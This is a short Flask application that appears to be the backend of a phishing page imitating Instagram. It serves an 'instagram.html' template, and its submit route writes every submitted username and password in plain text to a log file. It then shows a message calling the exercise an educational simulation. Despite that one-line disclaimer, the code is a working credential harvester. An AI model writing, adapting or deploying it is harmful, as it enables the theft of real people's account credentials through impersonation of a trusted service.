from flask import Flask, render_template, request
import os

app = Flask(__name__)
os.makedirs("logs", exist_ok=True)

@app.route("/")
def index():
    return render_template("instagram.html")

@app.route("/submit", methods=["POST"])
def submit():
    username = request.form.get("username")
    password = request.form.get("password")

    with open("logs/credentials_log.txt", "a") as f:
        f.write(f"Username: {username} | Password: {password}\n")

    return "<h3 style='text-align:center;'>Simulation complete. This is for educational awareness only.</h3>"

if __name__ == "__main__":
    app.run(debug=True)
